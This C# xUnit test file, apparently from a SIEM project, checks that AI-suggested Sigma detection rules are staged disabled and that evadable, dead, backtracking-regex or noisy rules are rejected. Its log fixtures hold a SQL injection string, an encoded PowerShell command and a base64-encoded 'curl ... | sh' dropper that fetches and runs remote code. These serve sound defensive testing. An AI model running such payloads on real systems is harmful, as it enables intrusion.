// Copyright (c) 2026 TUM Trust Security. All rights reserved.
// Copyright (c) 2026 Pasit Boonpanase and Patchanon Wongtangton. All rights reserved.
// Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0-or-later). See LICENSE in the project root for license information.

using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text.Json;
using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;
using Tum.Siem.Domain.Configuration;
using Tum.Siem.Infrastructure.Detection;
using Tum.Trust.Security.Core.Models.Logging;
using Tum.Trust.Security.Core.Models.Sigma;
using Tum.Trust.Security.Infrastructure.Sigma;
using Xunit;

namespace Tum.Trust.Security.Tests
{
    /// <summary>AI-suggested Sigma rules pass a stricter gate than hand-written ones, and never go live on arrival.</summary>
    public class AiSuggestedRuleGateTests : IDisposable
    {
        private static readonly JsonSerializerOptions CaseInsensitiveJsonOptions = new() { PropertyNameCaseInsensitive = true };
        private readonly string _dir = Path.Combine(Path.GetTempPath(), "ai_rule_gate_" + Guid.NewGuid().ToString("N"));
        private readonly SigmaRuleEngine _engine = new();
        private readonly SigmaRuleLoaderService _loader;

        private static readonly TumLogEntry Sqli = new()
        {
            EventName = "HTTP.EXPLOIT.SQLI",
            ClientIp = "198.51.100.10",
            HttpMethod = "GET",
            RequestPath = "/shop/item",
            PayloadSanitized = "GET /shop/item?id=1' UNION SELECT username,password FROM users--",
        };

        private static readonly TumLogEntry EncodedPowerShell = new()
        {
            EventName = "PROCESS.CREATE",
            ClientIp = "198.51.100.20",
            PayloadSanitized = "powershell.exe -nop -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
        };

        public AiSuggestedRuleGateTests()
        {
            Directory.CreateDirectory(_dir);
            // The shipped corpus, copied into this test's rules directory.
            string rulesDir = Path.Combine(_dir, "rules");
            Directory.CreateDirectory(Path.Combine(rulesDir, "baseline"));
            File.Copy(Path.Combine(ShippedRulesDirectory(), "baseline", "benign_events.json"), Path.Combine(rulesDir, "baseline", "benign_events.json"));
            _loader = Loader(_engine, rulesDir);
        }

        private SigmaRuleLoaderService Loader(SigmaRuleEngine engine, string rulesDir) => new(
            engine,
            Options.Create(new SiemServerOptions { StorageDirectory = _dir, RulesDirectory = rulesDir }),
            NullLogger<SigmaRuleLoaderService>.Instance);

        private static string ShippedRulesDirectory()
        {
            for (var dir = new DirectoryInfo(AppContext.BaseDirectory); dir != null; dir = dir.Parent)
            {
                string candidate = Path.Combine(dir.FullName, "rules");
                if (File.Exists(Path.Combine(candidate, "baseline", "benign_events.json")))
                {
                    return candidate;
                }
            }

            throw new DirectoryNotFoundException("rules");
        }

        public void Dispose()
        {
            GC.SuppressFinalize(this);
            try { Directory.Delete(_dir, true); } catch { }
        }

        private static string Rule(string id, string detection) => $@"
title: AI Suggested {id}
id: {id}
status: stable
level: high
logsource:
  category: webserver
  product: tumlog
detection:
{detection}
  condition: selection
";

        private SigmaRule Register(string id, string detection, params TumLogEntry[] positives)
            => _loader.RegisterAiSuggestedFromYaml(Rule(id, detection), positives);

        private InvalidOperationException Rejected(string id, string detection, params TumLogEntry[] positives)
        {
            var ex = Assert.Throws<InvalidOperationException>(() => Register(id, detection, positives));
            Assert.DoesNotContain(_engine.GetRules(), r => r.Id == id);
            return ex;
        }

        [Fact]
        public void Without_The_Baseline_Corpus_AI_Rules_Are_Refused()
        {
            string empty = Path.Combine(_dir, "empty-rules");
            Directory.CreateDirectory(empty);

            var ex = Assert.Throws<InvalidOperationException>(() =>
                Loader(new SigmaRuleEngine(), empty).RegisterAiSuggestedFromYaml(Rule("ai-nocorpus", "  selection:\n    PayloadSanitized|contains: 'UNION SELECT'"), new[] { Sqli }));
            Assert.Contains("baseline corpus", ex.Message, StringComparison.Ordinal);
        }

        [Fact]
        public void A_Corpus_Smaller_Than_200_Events_Fails_Closed()
        {
            string small = Path.Combine(_dir, "small-rules");
            Directory.CreateDirectory(Path.Combine(small, "baseline"));
            File.WriteAllText(Path.Combine(small, "baseline", "benign_events.json"), "[{\"EventName\":\"SYSTEM.HEARTBEAT\"}]");

            var ex = Assert.Throws<InvalidOperationException>(() =>
                Loader(new SigmaRuleEngine(), small).RegisterAiSuggestedFromYaml(Rule("ai-small", "  selection:\n    PayloadSanitized|contains: 'UNION SELECT'"), new[] { Sqli }));
            Assert.Contains("at least 200", ex.Message, StringComparison.Ordinal);
        }

        [Fact]
        public void A_Passing_Rule_Is_Tagged_And_Staged_Disabled_And_Experimental_Across_Restarts()
        {
            var rule = Register("ai-ok-001", "  selection:\n    PayloadSanitized|contains: 'UNION SELECT'", Sqli);

            Assert.Contains(SigmaRuleLoaderService.AiSuggestedTag, rule.Tags);
            Assert.False(rule.Enabled);
            Assert.Equal("experimental", rule.Status);
            Assert.False(Assert.Single(_engine.GetRules(), r => r.Id == "ai-ok-001").Enabled);
            Assert.DoesNotContain(_engine.Evaluate(Sqli), m => m.RuleId == "ai-ok-001");   // a staged rule never fires

            string persisted = File.ReadAllText(Directory.GetFiles(Path.Combine(_dir, "custom_rules"), "*ai-ok-001*").Single());
            Assert.Contains(SigmaRuleLoaderService.AiSuggestedTag, persisted);
            Assert.Contains("experimental", persisted);

            // A restart reloads it, still disabled.
            var engine2 = new SigmaRuleEngine();
            Loader(engine2, Path.Combine(_dir, "rules")).LoadAllRules();
            Assert.False(Assert.Single(engine2.GetRules(), r => r.Id == "ai-ok-001").Enabled);
        }

        [Fact]
        public void A_Rule_Wrapped_In_A_Markdown_Code_Fence_Is_Unwrapped()
        {
            string fenced = "```yaml\n" + Rule("ai-fenced", "  selection:\n    PayloadSanitized|contains: 'UNION SELECT'").Trim() + "\n```";
            Assert.Equal("ai-fenced", _loader.RegisterAiSuggestedFromYaml(fenced, new[] { Sqli }).Id);
        }

        [Fact]
        public void Without_A_Lab_Capture_The_Rule_Is_Refused()
        {
            var ex = Rejected("ai-noproof", "  selection:\n    PayloadSanitized|contains: 'UNION SELECT'");
            Assert.Contains("no lab capture", ex.Message, StringComparison.Ordinal);
        }

        [Fact]
        public void A_Rule_That_Matches_None_Of_The_Lab_Capture_Is_A_Dead_Rule()
        {
            var ex = Rejected("ai-dead", "  selection:\n    PayloadSanitized|contains: 'xp_cmdshell'", Sqli);
            Assert.Contains("dead rule", ex.Message, StringComparison.Ordinal);
        }

        [Fact]
        public void A_Rule_Evaded_By_Slash_Flags_Is_Rejected_But_The_Windash_Form_Passes()
        {
            var ex = Rejected("ai-dash", "  selection:\n    PayloadSanitized|contains: ' -enc '", EncodedPowerShell);
            Assert.Contains("windash", ex.Message, StringComparison.Ordinal);

            Assert.Equal("ai-windash", Register("ai-windash", "  selection:\n    PayloadSanitized|windash|contains: ' -enc '", EncodedPowerShell).Id);
        }

        [Fact]
        public void A_Rule_Tied_To_One_Base64_Offset_Is_Rejected_But_The_Base64offset_Form_Passes()
        {
            string encoded = Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes("curl http://203.0.113.50/x | sh"));
            var dropper = new TumLogEntry { EventName = "PROCESS.CREATE", PayloadSanitized = $"echo {encoded} | base64 -d | sh" };

            var ex = Rejected("ai-b64-literal", $"  selection:\n    PayloadSanitized|contains: '{encoded[..12]}'", dropper);
            Assert.Contains("base64offset", ex.Message, StringComparison.Ordinal);

            Assert.Equal("ai-b64-offset", Register("ai-b64-offset", "  selection:\n    PayloadSanitized|base64offset|contains: 'curl http'", dropper).Id);
        }

        [Fact]
        public void A_Catastrophic_Backtracking_Regex_Is_Rejected()
        {
            var ex = Rejected("ai-redos", "  selection:\n    PayloadSanitized|re: '^(a|aa)+$'", new TumLogEntry { EventName = "X", PayloadSanitized = "aaaa" });
            Assert.Contains("backtracking", ex.Message, StringComparison.Ordinal);
        }

        [Fact]
        public void A_Backtracking_Regex_Behind_Another_Condition_Is_Still_Timed()
        {
            // The generic probe fails EventName first, so the regex only runs on near-misses built from the sample.
            var ex = Rejected("ai-redos-guarded", "  selection:\n    EventName: 'APP.LOG'\n    PayloadSanitized|re: '^(a|aa)+$'",
                new TumLogEntry { EventName = "APP.LOG", PayloadSanitized = "aaaa" });
            Assert.Contains("backtracking", ex.Message, StringComparison.Ordinal);
        }

        [Theory]
        [InlineData("  selection:\n    PayloadSanitized|contains: '*'")]
        [InlineData("  selection:\n    EventName: '*'\n    ClientIp: '**'")]
        public void Wildcard_Only_Selections_Are_Rejected(string detection)
        {
            var ex = Rejected("ai-wild", detection, Sqli);
            Assert.Contains("wildcard", ex.Message, StringComparison.OrdinalIgnoreCase);
        }

        [Fact]
        public void A_Rule_That_Fires_On_Benign_Baseline_Traffic_Is_Rejected_By_The_Dry_Run()
        {
            var ex = Rejected("ai-broad", "  selection:\n    EventName|startswith: 'HTTP'", Sqli);
            Assert.Contains("dry-run", ex.Message, StringComparison.OrdinalIgnoreCase);
        }

        [Fact]
        public void The_Same_Broad_Rule_Is_Still_Accepted_Through_The_Manual_Path()
        {
            // The gate applies to AI output only; hand-written rules keep the existing behaviour.
            var rule = _loader.RegisterFromYaml(Rule("manual-broad", "  selection:\n    EventName|startswith: 'HTTP'"));
            Assert.DoesNotContain(SigmaRuleLoaderService.AiSuggestedTag, rule.Tags);
            Assert.True(rule.Enabled);
        }

        [Fact]
        public void The_Shipped_Benign_Corpus_Is_Large_Varied_And_Raises_Nothing_From_The_Shipped_Rules()
        {
            string rulesDir = ShippedRulesDirectory();
            var corpus = JsonSerializer.Deserialize<List<TumLogEntry>>(
                File.ReadAllText(Path.Combine(rulesDir, "baseline", "benign_events.json")),
                CaseInsensitiveJsonOptions)!;

            Assert.True(corpus.Count >= SigmaRuleLoaderService.MinBenignCorpusSize, $"corpus has {corpus.Count} events");
            foreach (string family in new[] { "HTTP.", "APP.JAVA", "APP.PHP", "OT.", "M365." })
            {
                Assert.True(corpus.Count(e => (e.EventName ?? string.Empty).StartsWith(family, StringComparison.Ordinal)) >= 20, family);
            }

            var engine = new SigmaRuleEngine();
            Assert.True(Loader(engine, rulesDir).LoadAllRules() > 0);

            var falsePositives = corpus.SelectMany(e => engine.Evaluate(e).Select(m => $"{e.EventName}: {m.RuleTitle}")).ToList();
            Assert.True(falsePositives.Count == 0, string.Join(Environment.NewLine, falsePositives));
        }

        [Fact]
        public void Direct_Yaml_And_Upload_Reject_Ai_And_Purple_Provenance_Tags()
        {
            string aiTaggedYaml = $"""
                title: Bypassed AI Rule
                id: 99999999-1111-2222-3333-444444444444
                tags:
                  - {SigmaRuleLoaderService.AiSuggestedTag}
                detection:
                  selection:
                    EventName: 'AUTH.FAILED'
                  condition: selection
                """;
            var ex = Assert.Throws<InvalidOperationException>(() => _loader.RegisterFromYaml(aiTaggedYaml));
            Assert.Contains("AI rule gate", ex.Message, StringComparison.Ordinal);

            string purpleTaggedYaml = aiTaggedYaml.Replace(SigmaRuleLoaderService.AiSuggestedTag, PurpleRuleSynthesisService.SynthesizedTag, StringComparison.Ordinal);
            using var stream = new MemoryStream(System.Text.Encoding.UTF8.GetBytes(purpleTaggedYaml));
            var upload = _loader.ImportFromFiles([("purple.yml", stream)]);
            Assert.Equal(0, upload.ImportedCount);
            Assert.Equal(1, upload.FailedCount);
        }
    }
}
